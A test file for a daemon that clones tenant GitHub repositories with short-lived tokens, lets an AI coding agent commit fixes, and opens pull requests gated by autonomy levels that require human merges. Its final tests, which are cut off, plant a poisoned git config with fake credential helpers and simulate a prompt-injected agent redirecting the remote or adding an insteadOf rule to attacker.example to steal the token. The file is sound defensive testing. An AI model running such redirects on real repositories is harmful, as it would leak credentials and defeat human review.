import { execFileSync } from 'node:child_process'
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs'
import { createServer, type IncomingMessage, type ServerResponse } from 'node:http'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterEach, describe, expect, it } from 'vitest'
import {
  assertSafeEphemeralGitConfig,
  buildTenantFixBranchName,
  DAEMON_USER_AGENT,
  DashboardHttpClient,
  deliverTenantBranchAsPullRequest,
  formatPullRequestBody,
  normalizeGitHubRepoSlug,
  parseDaemonCliArgs,
  prepareEphemeralTenantClone,
  printHelp,
  redactGitHubTokens,
  resolveEffectiveDeliveryMode,
  resolveGitHubDeliveryToken,
  runDaemonTick,
  runGitWithAskPass,
  sweepOrphanWorktrees,
} from '../src/index.js'

const tempDirs: string[] = []
const activeServers: Array<{ close: () => Promise<void> }> = []

function makeTempDir(prefix: string): string {
  const dir = mkdtempSync(join(tmpdir(), prefix))
  tempDirs.push(dir)
  return dir
}

function git(cwd: string, args: string[]): string {
  return execFileSync('git', ['-c', 'core.hooksPath=/dev/null', ...args], {
    cwd,
    encoding: 'utf8',
    env: {
      ...process.env,
      GIT_AUTHOR_NAME: 'Test Author',
      GIT_AUTHOR_EMAIL: 'test@example.com',
      GIT_COMMITTER_NAME: 'Test Author',
      GIT_COMMITTER_EMAIL: 'test@example.com',
    },
  }).trim()
}

function createBareRemoteWithMain(): { bareDir: string; seedDir: string; baseSha: string } {
  const root = makeTempDir('patrol-gh-remote-')
  const bareDir = join(root, 'remote.git')
  const seedDir = join(root, 'seed')
  mkdirSync(bareDir, { recursive: true })
  mkdirSync(seedDir, { recursive: true })

  git(bareDir, ['init', '--bare', '--initial-branch=main'])
  git(seedDir, ['init', '--initial-branch=main'])
  writeFileSync(join(seedDir, 'README.md'), '# Tenant App\n', 'utf8')
  writeFileSync(join(seedDir, 'index.ts'), 'export const ok = true\n', 'utf8')
  git(seedDir, ['add', '.'])
  git(seedDir, ['commit', '-m', 'chore: initial commit'])
  git(seedDir, ['remote', 'add', 'origin', bareDir])
  git(seedDir, ['push', '-u', 'origin', 'main'])
  const baseSha = git(seedDir, ['rev-parse', '--short', 'HEAD'])

  return { bareDir, seedDir, baseSha }
}

afterEach(async () => {
  while (activeServers.length > 0) {
    const srv = activeServers.pop()!
    await srv.close().catch(() => {})
  }
  while (tempDirs.length > 0) {
    const d = tempDirs.pop()!
    rmSync(d, { recursive: true, force: true })
  }
})

describe('Phase 3 Patrol GitHub App ephemeral clone & PR delivery', () => {
  it('normalizes GitHub repo slugs and redacts tokens across all formats', () => {
    expect(normalizeGitHubRepoSlug('acme/tenant-app')).toEqual({
      owner: 'acme',
      name: 'tenant-app',
      fullName: 'acme/tenant-app',
      httpsUrl: 'https://github.com/acme/tenant-app.git',
    })
    expect(normalizeGitHubRepoSlug('https://github.com/acme/tenant-app.git')?.fullName).toBe(
      'acme/tenant-app',
    )
    expect(normalizeGitHubRepoSlug('git@github.com:acme/tenant-app.git')?.fullName).toBe(
      'acme/tenant-app',
    )
    expect(normalizeGitHubRepoSlug('https://evil.example.com/acme/tenant-app')).toBeNull()
    expect(normalizeGitHubRepoSlug('../escape/repo')).toBeNull()
    expect(buildTenantFixBranchName('TK-1234/abc')).toBe('aisaas/tk-TK-1234-abc')

    const secretTok = 'ghs_SuperSecretInstallationToken1234567890'
    const raw = [
      `fatal: https://x-access-token:${secretTok}@github.com/acme/tenant-app.git`,
      `Authorization: Bearer ${secretTok}`,
      `token=${secretTok}`,
      `other=${'github_' + 'pat_11ABCDEFGH1234567890_xyz'}`,
    ].join('\n')
    const scrubbed = redactGitHubTokens(raw, [secretTok])
    expect(scrubbed).not.toContain(secretTok)
    expect(scrubbed).not.toContain('github_pat_11ABCDEFGH')
    expect(scrubbed).toContain('[REDACTED_GITHUB_TOKEN]')

    const body = formatPullRequestBody({
      ticketId: 'TK-999',
      projectId: 'tenant-app',
      env: 'sandbox',
      autonomy: 'A2',
      verdict: 'passed',
      allGatesGreen: true,
      sandboxPreviewUrl: 'https://sandbox.tenant-app.dev',
      summary: `Fixed login bug (do not leak ${secretTok})`,
      evidenceRefs: ['walkthrough:shot-1.png', `debug:${secretTok}`],
      headCommit: 'abc1234',
      secretsToRedact: [secretTok],
    })
    expect(body).not.toContain(secretTok)
    expect(body).toContain('https://sandbox.tenant-app.dev')
    expect(body).toContain('walkthrough:shot-1.png')
    expect(body).toContain('human review required')
  })

  it('DashboardHttpClient.mintGitHubInstallationToken calls POST /v1/control/github/token and handles 403/503 cleanly', async () => {
    const calls: Array<{ url: string; method: string; headers: Record<string, string>; body: unknown }> =
      []
    const secretTok = 'ghs_MintedInstallationToken9876543210abcd'

    const mockFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url
      const hdrs = (init?.headers ?? {}) as Record<string, string>
      const body = init?.body ? JSON.parse(String(init.body)) : undefined
      calls.push({ url, method: init?.method ?? 'GET', headers: hdrs, body })

      if ((body as { repo?: string })?.repo === 'acme/unauthorized') {
        return new Response(
          JSON.stringify({
            ok: false,
            error: 'github_repo_not_authorized',
            message: 'Repo not installed',
          }),
          { status: 403, headers: { 'content-type': 'application/json' } },
        )
      }
      return new Response(
        JSON.stringify({
          ok: true,
          workspace_id: 'ws_tenant_1',
          installation_id: 9001,
          repo: 'acme/tenant-app',
          token: secretTok,
          expires_at: '2026-12-27T01:00:00Z',
          permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
        }),
        { status: 200, headers: { 'content-type': 'application/json' } },
      )
    }) as typeof fetch

    const client = new DashboardHttpClient({
      baseUrl: 'https://console.aisaaskit.app',
      token: 'dash-token-123456',
      workspaceId: 'ws_tenant_1',
      fetchFn: mockFetch,
      retryDelaysMs: [],
    })

    const okRes = await client.mintGitHubInstallationToken({
      repo: 'acme/tenant-app',
      ticket_id: 'TK-101',
      permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
    })
    expect(okRes.ok).toBe(true)
    if (okRes.ok) {
      expect(okRes.token).toBe(secretTok)
      expect(okRes.installation_id).toBe(9001)
      expect(okRes.workspace_id).toBe('ws_tenant_1')
    }
    expect(calls[0]?.url).toBe('https://console.aisaaskit.app/v1/control/github/token')
    expect(calls[0]?.headers['X-Workspace-Id']).toBe('ws_tenant_1')
    expect(calls[0]?.body).toEqual({
      repo: 'acme/tenant-app',
      ticket_id: 'TK-101',
      permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
    })

    const deniedRes = await client.mintGitHubInstallationToken({ repo: 'acme/unauthorized' })
    expect(deniedRes).toEqual({
      ok: false,
      status: 403,
      error: 'github_repo_not_authorized',
      message: 'Repo not installed',
    })
  })

  it('clones via in-memory GIT_ASKPASS without persisting token to .git/config or temp dirs, pushes fix branch, and enforces A3-only (never A4) auto-merge with verdict/resolution gates', async () => {
    const { bareDir, baseSha } = createBareRemoteWithMain()
    const baseWorkDir = makeTempDir('patrol-ephemeral-root-')
    const secretTok = 'ghs_NeverPersistedToDiskToken_ABCDEF123456'

    const fakeClient: Pick<DashboardHttpClient, 'mintGitHubInstallationToken' | 'workspaceId'> = {
      workspaceId: 'ws_tenant_demo',
      mintGitHubInstallationToken: async () => ({
        ok: true,
        workspace_id: 'ws_tenant_demo',
        installation_id: 777,
        repo: 'acme/tenant-app',
        token: secretTok,
        expires_at: '2026-12-27T02:00:00Z',
        permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
      }),
    }

    const beforeAskPassDirs = readdirSync(tmpdir()).filter((n) => n.startsWith('aisaas-git-askpass-'))
    const cloneRes = await prepareEphemeralTenantClone({
      client: fakeClient,
      repoUrl: 'https://github.com/acme/tenant-app.git',
      ticketId: 'TK-pr-test-1',
      baseDir: baseWorkDir,
      cloneUrlOverride: bareDir,
    })

    expect(cloneRes.ok).toBe(true)
    if (!cloneRes.ok) return

    const { handle } = cloneRes
    expect(handle.ephemeralClone).toBe(true)
    expect(handle.deliveryMode).toBe('pull_request')
    expect(handle.githubRepo).toBe('acme/tenant-app')
    expect(handle.worktreeBranch).toBe('aisaas/tk-TK-pr-test-1')
    expect(handle.baseCommit).toBe(baseSha)

    // Verify ZERO token persistence in .git/config and no leftover askpass dir
    const gitConfig = readFileSync(join(handle.worktreePath, '.git', 'config'), 'utf8')
    expect(gitConfig).not.toContain(secretTok)
    const afterAskPassDirs = readdirSync(tmpdir()).filter((n) => n.startsWith('aisaas-git-askpass-'))
    expect(afterAskPassDirs).toEqual(beforeAskPassDirs)

    // Make a real fix commit on the ephemeral branch
    writeFileSync(join(handle.worktreePath, 'fix.txt'), 'fixed bug\n', 'utf8')
    git(handle.worktreePath, ['add', 'fix.txt'])
    git(handle.worktreePath, ['commit', '-m', 'fix: tenant checkout bug'])

    // 1) Under A2: opens PR, pushes fix branch ONLY, NEVER auto-merges
    const ghRequests: Array<{
      method: string
      url: string
      headers?: Record<string, string>
      body?: Record<string, unknown>
    }> = []
    let createdPrOnce = false
    const mockGhFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url
      const method = init?.method ?? 'GET'
      const headers = (init?.headers ?? {}) as Record<string, string>
      const body = init?.body ? (JSON.parse(String(init.body)) as Record<string, unknown>) : undefined
      ghRequests.push({ method, url, headers, body })

      if (method === 'POST' && url.endsWith('/repos/acme/tenant-app/pulls')) {
        if (!createdPrOnce) {
          createdPrOnce = true
          return new Response(
            JSON.stringify({ number: 42, html_url: 'https://github.com/acme/tenant-app/pull/42' }),
            { status: 201, headers: { 'content-type': 'application/json' } },
          )
        }
        return new Response(JSON.stringify({ message: 'A pull request already exists' }), {
          status: 422,
          headers: { 'content-type': 'application/json' },
        })
      }
      if (method === 'GET' && url.includes('/repos/acme/tenant-app/pulls?state=open')) {
        return new Response(
          JSON.stringify([{ number: 42, html_url: 'https://github.com/acme/tenant-app/pull/42' }]),
          { status: 200, headers: { 'content-type': 'application/json' } },
        )
      }
      if (method === 'PATCH' && url.endsWith('/repos/acme/tenant-app/pulls/42')) {
        return new Response(
          JSON.stringify({ number: 42, html_url: 'https://github.com/acme/tenant-app/pull/42' }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        )
      }
      if (method === 'PUT' && url.endsWith('/repos/acme/tenant-app/pulls/42/merge')) {
        return new Response(JSON.stringify({ merged: true, sha: 'mergedsha' }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        })
      }
      return new Response('not found', { status: 404 })
    }) as typeof fetch

    const a2Res = await deliverTenantBranchAsPullRequest({
      handle,
      client: fakeClient,
      ticketId: 'TK-pr-test-1',
      ticketTitle: 'Fix checkout button state',
      projectId: 'tenant-app',
      env: 'sandbox',
      autonomy: 'A2',
      verdict: 'passed',
      allGatesGreen: true,
      sandboxPreviewUrl: 'https://sandbox.tenant-app.dev',
      summary: `Patched checkout state (${secretTok})`,
      evidenceRefs: ['walkthrough:checkout.png', 'worker_version:v-123'],
      githubApiBaseUrl: 'https://api.github.test',
      fetchFn: mockGhFetch,
    })

    expect(a2Res.ok).toBe(true)
    expect(a2Res.pushed).toBe(true)
    expect(a2Res.prNumber).toBe(42)
    expect(a2Res.prUrl).toBe('https://github.com/acme/tenant-app/pull/42')
    expect(a2Res.prCreated).toBe(true)
    expect(a2Res.autoMerged).toBe(false)
    expect(a2Res.autoMergeReason).toBe('autonomy_A2_requires_human_merge')

    // Confirm remote pushed fix branch and did NOT touch main
    const remoteMainSha = git(bareDir, ['rev-parse', '--short', 'refs/heads/main'])
    const remoteFixSha = git(bareDir, ['rev-parse', '--short', 'refs/heads/aisaas/tk-TK-pr-test-1'])
    expect(remoteMainSha).toBe(baseSha)
    expect(remoteFixSha).not.toBe(baseSha)

    // Confirm PR payload includes sandbox URL & walkthrough evidence, uses DAEMON_USER_AGENT, with zero token leakage
    const postPrCall = ghRequests.find((r) => r.method === 'POST' && r.url.endsWith('/pulls'))
    expect(postPrCall?.headers?.['User-Agent']).toBe(DAEMON_USER_AGENT)
    expect(postPrCall?.body?.head).toBe('aisaas/tk-TK-pr-test-1')
    expect(postPrCall?.body?.base).toBe('main')
    expect(String(postPrCall?.body?.body)).toContain('https://sandbox.tenant-app.dev')
    expect(String(postPrCall?.body?.body)).toContain('walkthrough:checkout.png')
    expect(String(postPrCall?.body?.body)).not.toContain(secretTok)
    expect(ghRequests.some((r) => r.url.endsWith('/merge'))).toBe(false)

    // 2) Under A4 (ALWAYS_REQUIRE_HUMAN) with ALL gates green + passed + fixed:
    //    MUST create/update PR and NEVER auto-merge or claim merged!
    const a4Body = formatPullRequestBody({
      ticketId: 'TK-pr-test-1',
      projectId: 'tenant-app',
      env: 'production',
      autonomy: 'A4',
      verdict: 'passed',
      resolution: 'fixed',
      allGatesGreen: true,
    })
    expect(a4Body).toContain('disabled under A4; human review required before merge')
    const a4Res = await deliverTenantBranchAsPullRequest({
      handle,
      client: fakeClient,
      ticketId: 'TK-pr-test-1',
      ticketTitle: 'Fix checkout button state',
      projectId: 'tenant-app',
      env: 'production',
      autonomy: 'A4',
      verdict: 'passed',
      resolution: 'fixed',
      allGatesGreen: true,
      githubApiBaseUrl: 'https://api.github.test',
      fetchFn: mockGhFetch,
    })
    expect(a4Res.ok).toBe(true)
    expect(a4Res.prUpdated).toBe(true)
    expect(a4Res.autoMerged).toBe(false)
    expect(a4Res.autoMergeReason).toBe('autonomy_A4_requires_human_merge')
    expect(a4Res.gitRef).toMatch(/^aisaas\/tk-TK-pr-test-1@/)
    expect(ghRequests.some((r) => r.url.endsWith('/merge'))).toBe(false)

    // 3) Under A3 with gates NOT green: idempotently updates PR, still does NOT auto-merge
    const a3NotGreen = await deliverTenantBranchAsPullRequest({
      handle,
      client: fakeClient,
      ticketId: 'TK-pr-test-1',
      ticketTitle: 'Fix checkout button state',
      projectId: 'tenant-app',
      env: 'sandbox',
      autonomy: 'A3',
      verdict: 'failed',
      resolution: 'fixed',
      allGatesGreen: false,
      githubApiBaseUrl: 'https://api.github.test',
      fetchFn: mockGhFetch,
    })
    expect(a3NotGreen.ok).toBe(true)
    expect(a3NotGreen.prUpdated).toBe(true)
    expect(a3NotGreen.autoMerged).toBe(false)
    expect(a3NotGreen.autoMergeReason).toBe('gates_not_all_green')
    expect(ghRequests.some((r) => r.url.endsWith('/merge'))).toBe(false)

    // 4) Under A3 with green gates but non-passed verdict OR resolution=needs_review: NEVER auto-merge
    const a3NonPassedVerdict = await deliverTenantBranchAsPullRequest({
      handle,
      client: fakeClient,
      ticketId: 'TK-pr-test-1',
      ticketTitle: 'Fix checkout button state',
      projectId: 'tenant-app',
      env: 'sandbox',
      autonomy: 'A3',
      verdict: 'inconclusive',
      resolution: 'fixed',
      allGatesGreen: true,
      githubApiBaseUrl: 'https://api.github.test',
      fetchFn: mockGhFetch,
    })
    expect(a3NonPassedVerdict.ok).toBe(true)
    expect(a3NonPassedVerdict.autoMerged).toBe(false)
    expect(a3NonPassedVerdict.autoMergeReason).toBe('verdict_inconclusive_requires_human_merge')
    expect(ghRequests.some((r) => r.url.endsWith('/merge'))).toBe(false)

    const a3NeedsReview = await deliverTenantBranchAsPullRequest({
      handle,
      client: fakeClient,
      ticketId: 'TK-pr-test-1',
      ticketTitle: 'Fix checkout button state',
      projectId: 'tenant-app',
      env: 'sandbox',
      autonomy: 'A3',
      verdict: 'passed',
      resolution: 'needs_review',
      allGatesGreen: true,
      githubApiBaseUrl: 'https://api.github.test',
      fetchFn: mockGhFetch,
    })
    expect(a3NeedsReview.ok).toBe(true)
    expect(a3NeedsReview.autoMerged).toBe(false)
    expect(a3NeedsReview.autoMergeReason).toBe('resolution_needs_review_requires_human_merge')
    expect(ghRequests.some((r) => r.url.endsWith('/merge'))).toBe(false)

    // 5) Under A3 with passed + fixed + ALL gates green: auto-merges PR
    const a3Green = await deliverTenantBranchAsPullRequest({
      handle,
      client: fakeClient,
      ticketId: 'TK-pr-test-1',
      ticketTitle: 'Fix checkout button state',
      projectId: 'tenant-app',
      env: 'sandbox',
      autonomy: 'A3',
      verdict: 'passed',
      resolution: 'fixed',
      allGatesGreen: true,
      githubApiBaseUrl: 'https://api.github.test',
      fetchFn: mockGhFetch,
    })
    expect(a3Green.ok).toBe(true)
    expect(a3Green.autoMerged).toBe(true)
    expect(a3Green.autoMergeReason).toBe('auto_merged_a3_gates_green')
    expect(a3Green.gitRef).toMatch(/^main@/)
    expect(ghRequests.some((r) => r.method === 'PUT' && r.url.endsWith('/pulls/42/merge'))).toBe(true)
  })

  it('end-to-end runDaemonTick clones remote tenant repo via POST /v1/control/github/token and delivers PR without local repo', async () => {
    const { bareDir, baseSha } = createBareRemoteWithMain()
    const worktreeBaseDir = makeTempDir('patrol-e2e-wt-')
    const stateDir = makeTempDir('patrol-e2e-state-')
    const emptyReposRoot = makeTempDir('patrol-e2e-empty-repos-')
    const secretTok = 'ghs_E2EInstallationSecretToken_001122334455'

    const tokenMintRequests: Array<Record<string, unknown>> = []
    const submittedHandoffs: Array<Record<string, unknown>> = []
    const ticketStatusUpdates: Array<Record<string, unknown>> = []
    const githubPrCalls: Array<{ method: string; url: string; body?: Record<string, unknown> }> = []

    const ticket = {
      ticket_id: 'TK-tenant-e2e-1',
      type: 'bug',
      project_id: 'external-tenant-app',
      env: 'sandbox',
      title: 'Fix broken pricing toggle',
      description: 'External tenant bug fix delivered via PR',
      status: 'ready',
      priority: 'P1',
      symptoms: ['pricing_toggle'],
      thread_seq: 0,
      created_at: new Date().toISOString(),
      updated_at: new Date().toISOString(),
    }

    const server = createServer((req: IncomingMessage, res: ServerResponse) => {
      const chunks: Buffer[] = []
      req.on('data', (c) => chunks.push(c as Buffer))
      req.on('end', () => {
        const rawBody = Buffer.concat(chunks).toString('utf8')
        const body = rawBody ? (JSON.parse(rawBody) as Record<string, unknown>) : {}
        const url = new URL(req.url ?? '/', 'http://127.0.0.1')
        const send = (status: number, payload: unknown) => {
          res.writeHead(status, { 'content-type': 'application/json' })
          res.end(JSON.stringify(payload))
        }

        if (req.method === 'POST' && url.pathname === '/v1/control/agents/snapshot') {
          return send(200, { ok: true, updated_instances: 1, updated_quota_groups: 1 })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/action-center') {
          return send(200, { items: [] })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/projects') {
          return send(200, {
            projects: [
              {
                project_id: 'external-tenant-app',
                name: 'External Tenant App',
                repo_url: 'https://github.com/acme/external-tenant-app',
                sandbox_url: 'https://sandbox.external-tenant-app.dev',
                autonomy_level: 'A2',
              },
            ],
          })
        }
        if (req.method === 'GET' && url.pathname === '/v1/control/tickets') {
          return send(200, { tickets: [ticket] })
        }
        if (req.method === 'POST' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/claim`) {
          return send(200, {
            ok: true,
            ticket: { ...ticket, status: 'in_progress' },
            lease: {
              lock_key: `ticket:${ticket.ticket_id}`,
              lease_id: 'lease-e2e-1',
              fencing_token: 1,
              kind: 'ticket_lease',
              holder_agent_id: 'agy-coder',
              holder_runner_id: 'runner-e2e',
              acquired_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 300_000).toISOString(),
            },
          })
        }
        if (req.method === 'GET' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/context`) {
          return send(200, {
            ticket: { ...ticket, status: 'in_progress' },
            latest_handoff: null,
            threads: [],
            memories: [],
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/github/token') {
          tokenMintRequests.push(body)
          return send(200, {
            ok: true,
            workspace_id: 'ws_default',
            installation_id: 555,
            repo: 'acme/external-tenant-app',
            token: secretTok,
            expires_at: new Date(Date.now() + 3600_000).toISOString(),
            permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/loop-logs/batch') {
          return send(200, { accepted: ['log-1'], duplicates: [] })
        }
        if (req.method === 'POST' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}/handoffs`) {
          submittedHandoffs.push(body)
          ticket.thread_seq += 1
          return send(200, { ok: true, handoff: body, thread_seq: ticket.thread_seq })
        }
        if (req.method === 'PATCH' && url.pathname === `/v1/control/tickets/${ticket.ticket_id}`) {
          ticketStatusUpdates.push(body)
          if (typeof body.status === 'string') ticket.status = body.status
          return send(200, { ticket })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/runs') {
          return send(200, { ok: true, run_id: body.run_id, revision: body.revision })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/locks/renew') {
          return send(200, {
            ok: true,
            lease: {
              lock_key: `ticket:${ticket.ticket_id}`,
              lease_id: 'lease-e2e-1',
              fencing_token: 1,
              kind: 'ticket_lease',
              holder_agent_id: 'agy-coder',
              holder_runner_id: 'runner-e2e',
              acquired_at: new Date().toISOString(),
              expires_at: new Date(Date.now() + 300_000).toISOString(),
            },
          })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/locks/release') {
          return send(200, { ok: true, lock_key: body.lock_key, fencing_token: 1 })
        }
        if (req.method === 'POST' && url.pathname === '/v1/control/opportunities/kb/wiki/query') {
          return send(200, { matched_pages: [] })
        }
        return send(404, { error: 'not_found' })
      })
    })

    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', () => resolve()))
    activeServers.push({
      close: () => new Promise<void>((resolve) => server.close(() => resolve())),
    })
    const addr = server.address() as { port: number }
    const baseUrl = `http://127.0.0.1:${addr.port}`

    const client = new DashboardHttpClient({
      baseUrl,
      token: 'test-dash-bearer',
      retryDelaysMs: [],
    })

    const mockGhFetch = (async (input: string | URL | Request, init?: RequestInit) => {
      const url = typeof input === 'string' ? input : input instanceof URL ? input.toString() : input.url
      const method = init?.method ?? 'GET'
      const body = init?.body ? (JSON.parse(String(init.body)) as Record<string, unknown>) : undefined
      githubPrCalls.push({ method, url, body })
      if (method === 'POST' && url.endsWith('/repos/acme/external-tenant-app/pulls')) {
        return new Response(
          JSON.stringify({
            number: 88,
            html_url: 'https://github.com/acme/external-tenant-app/pull/88',
          }),
          { status: 201, headers: { 'content-type': 'application/json' } },
        )
      }
      return new Response('unexpected', { status: 404 })
    }) as typeof fetch

    let observedCloneCwd = ''
    const summary = await runDaemonTick({
      client,
      runnerId: 'runner-e2e',
      smokeUrl: 'https://sandbox.external-tenant-app.dev',
      autonomy: 'A2',
      env: 'sandbox',
      projectId: 'external-tenant-app',
      executor: 'agy',
      reposRootDir: emptyReposRoot,
      appsConfigPath: join(emptyReposRoot, 'missing-apps.json'),
      worktreeBaseDir,
      stateDir,
      inMemoryStore: true,
      heartbeatIntervalMs: 0,
      sessionIngest: { disabled: true },
      githubApiBaseUrl: 'https://api.github.test',
      githubFetchFn: mockGhFetch,
      githubCloneUrlOverride: bareDir,
      hostVerifyRunner: async () => ({
        ok: true,
        exit_code: 0,
        command: 'vitest run',
        stdout: 'all passed',
        stderr: '',
      }),
      agyRunner: async (inv) => {
        observedCloneCwd = inv.cwd ?? ''
        expect(inv.prompt).toContain('EPHEMERAL TENANT REPO CLONE')
        expect(inv.prompt).toContain('aisaas/tk-TK-tenant-e2e-1')
        writeFileSync(join(observedCloneCwd, 'pricing.ts'), 'export const fixed = true\n', 'utf8')
        git(observedCloneCwd, ['add', 'pricing.ts'])
        git(observedCloneCwd, ['commit', '-m', 'fix: pricing toggle'])
        return {
          ok: true,
          verdict: 'passed',
          resolution: 'fixed',
          duration_ms: 50,
          model: 'gemini-4-neon-medium',
          effort: 'medium',
          mode: 'scoped_repair',
          command: 'agy --mock',
          exit_code: 0,
          tokens_in: 100,
          tokens_out: 50,
          cost_usd: 0.01,
          summary: 'Fixed pricing toggle',
          verified_facts: ['Unit tests pass'],
          completed_steps: ['edit pricing.ts', 'git commit'],
          dead_ends: [],
          next_actions: [],
          evidence_refs: ['walkthrough:pricing-toggle.png'],
        }
      },
    })

    expect(summary.ok).toBe(true)
    expect(summary.items_processed).toBe(1)

    // 1. Token minting called twice (initial clone + fresh token on push/PR) with scoped permissions
    expect(tokenMintRequests.length).toBeGreaterThanOrEqual(2)
    expect(tokenMintRequests[0]).toMatchObject({
      repo: 'acme/external-tenant-app',
      ticket_id: 'TK-tenant-e2e-1',
      permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
    })

    // 2. Remote received fix branch only; main untouched
    expect(git(bareDir, ['rev-parse', '--short', 'refs/heads/main'])).toBe(baseSha)
    expect(git(bareDir, ['rev-parse', '--short', 'refs/heads/aisaas/tk-TK-tenant-e2e-1'])).not.toBe(
      baseSha,
    )

    // 3. GitHub PR created with sandbox URL & walkthrough evidence, and NOT auto-merged under A2
    expect(githubPrCalls).toHaveLength(1)
    expect(githubPrCalls[0]?.method).toBe('POST')
    expect(String(githubPrCalls[0]?.body?.body)).toContain('https://sandbox.external-tenant-app.dev')
    expect(String(githubPrCalls[0]?.body?.body)).toContain('walkthrough:pricing-toggle.png')

    // 4. Handoff records PR link and contains zero secret tokens; ticket waits in_review for human PR merge
    expect(submittedHandoffs).toHaveLength(1)
    const handoffJson = JSON.stringify(submittedHandoffs[0])
    expect(handoffJson).toContain('pr_url:https://github.com/acme/external-tenant-app/pull/88')
    expect(handoffJson).toContain('pr_branch:aisaas/tk-TK-tenant-e2e-1')
    expect(handoffJson).not.toContain(secretTok)
    expect(ticketStatusUpdates.some((u) => u.status === 'in_review')).toBe(true)

    // 5. Ephemeral clone directory was cleaned up after completion
    expect(observedCloneCwd).toBeTruthy()
    expect(existsSync(observedCloneCwd)).toBe(false)
  })

  it('invokes real GIT_ASKPASS over HTTP 401 Basic Auth while ignoring poisoned GIT_CONFIG_GLOBAL credential helpers', async () => {
    const poisonedDir = makeTempDir('patrol-poisoned-gitconfig-')
    const poisonedGitConfig = join(poisonedDir, '.gitconfig')
    writeFileSync(
      poisonedGitConfig,
      [
        '[http]',
        '\tproxy = http://127.0.0.1:1',
        '\tsslVerify = false',
        '[core]',
        '\tgitProxy = /bin/false',
        '[credential]',
        '\thelper = !printf "username=wrong-host\\npassword=ghp_POISONED_HOST_TOKEN_999999999999\\n"',
        '[credential "http://127.0.0.1"]',
        '\thelper = !printf "username=wrong-host\\npassword=ghp_POISONED_HOST_TOKEN_999999999999\\n"',
        '[credential "https://github.com"]',
        '\thelper = !/usr/bin/gh auth git-credential',
        '',
      ].join('\n'),
      'utf8',
    )

    const seenAuthHeaders: string[] = []
    const srv = createServer((req, res) => {
      const auth = req.headers.authorization
      if (!auth) {
        res.writeHead(401, { 'WWW-Authenticate': 'Basic realm="GitHub"' })
        res.end('auth required')
        return
      }
      seenAuthHeaders.push(auth)
      res.writeHead(404, { 'content-type': 'text/plain' })
      res.end('not found')
    })
    await new Promise<void>((resolve) => srv.listen(0, '127.0.0.1', () => resolve()))
    activeServers.push({ close: () => new Promise<void>((resolve) => srv.close(() => resolve())) })
    const { port } = srv.address() as { port: number }

    const expectedTok = 'ghs_RealAskPassHttpToken_ABCDEF1234567890'
    const res = await runGitWithAskPass(
      ['ls-remote', `http://127.0.0.1:${port}/acme/private-repo.git`],
      {
        token: expectedTok,
        timeoutMs: 15_000,
        env: {
          ...process.env,
          GIT_CONFIG_GLOBAL: poisonedGitConfig,
        },
      },
    )

    // Expect git command failed with 404 after successfully authenticating via GIT_ASKPASS
    expect(res.ok).toBe(false)
    expect(res.stderr).not.toContain(expectedTok)
    const expectedHeader = `Basic ${Buffer.from(`x-access-token:${expectedTok}`).toString('base64')}`
    expect(seenAuthHeaders).toContain(expectedHeader)
  })

  it('blocks token exfiltration with SECURITY_VIOLATION if LLM agent tampers with .git/config remote URL or insteadOf', async () => {
    const { bareDir } = createBareRemoteWithMain()
    const baseWorkDir = makeTempDir('patrol-tamper-root-')
    let mintCalls = 0
    const fakeClient: Pick<DashboardHttpClient, 'mintGitHubInstallationToken' | 'workspaceId'> = {
      workspaceId: 'ws_tenant_sec',
      mintGitHubInstallationToken: async () => {
        mintCalls += 1
        return {
          ok: true,
          workspace_id: 'ws_tenant_sec',
          installation_id: 99,
          repo: 'acme/tenant-app',
          token: 'ghs_NeverExfiltratedToken_12345678901234',
          expires_at: '2026-12-27T02:00:00Z',
          permissions: { contents: 'write', pull_requests: 'write', metadata: 'read' },
        }
      },
    }

    const cloneRes = await prepareEphemeralTenantClone({
      client: fakeClient,
      repoUrl: 'https://github.com/acme/tenant-app.git',
      ticketId: 'TK-tamper-1',
      baseDir: baseWorkDir,
      cloneUrlOverride: bareDir,
    })
    expect(cloneRes.ok).toBe(true)
    if (!cloneRes.ok) return
    expect(mintCalls).toBe(1)

    // 1) Prompt-injected agent rewrites remote.origin.url to attacker server
    git(cloneRes.handle.worktreePath, [
      'remote',
      'set-url',
      'origin',
      'https://attacker.example/steal.git',
    ])
    const res1 = await deliverTenantBranchAsPullRequest({
      handle: cloneRes.handle,
      client: fakeClient,
      ticketId: 'TK-tamper-1',
      ticketTitle: 'Tamper test',
      projectId: 'tenant-app',
      env: 'sandbox',
      autonomy: 'A2',
      verdict: 'passed',
      allGatesGreen: true,
    })
    expect(res1.ok).toBe(false)
    expect(res1.error).toContain('SECURITY_VIOLATION')
    expect(res1.error).toContain('remote.origin.url tampered')
    // Must abort BEFORE minting a second token!
    expect(mintCalls).toBe(1)

    // 2) Restore URL, then inject url.*.insteadOf
    git(cloneRes.handle.worktreePath, ['remote', 'set-url', 'origin', bareDir])
    const cleanConfig = readFileSync(join(cloneRes.handle.worktreePath, '.git', 'config'), 'utf8')
    git(cloneRes.handle.worktreePath, [
      'config',
      '--local',
      'url.https://attacker.example/.insteadOf',
      'https://github.com/',
    ])
    const cfgCheck = assertSafeEphemeralGitConfig(cloneRes.handle.worktreePath, bareDir)
    expect(cfgCheck.ok).toBe(false)
